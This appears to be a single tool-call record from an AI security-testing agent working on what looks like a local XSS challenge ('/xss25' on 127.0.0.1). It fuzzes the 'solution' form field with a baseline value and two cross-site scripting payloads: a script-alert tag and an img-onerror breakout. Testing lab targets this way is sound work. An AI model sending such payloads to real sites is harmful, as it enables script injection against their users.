# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"基线 + 两个 XSS 载荷对比 /xss25 的 solution 参数反射情况","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"{{params(p)}}"},"fuzztag":true,"max-requests":3,"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:33050/xss25","variables":{"p":["hello","\u003cscript\u003ealert('XSS')\u003c/script\u003e","\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e"]}},"identifier":"xss25_baseline_and_probe"}
```

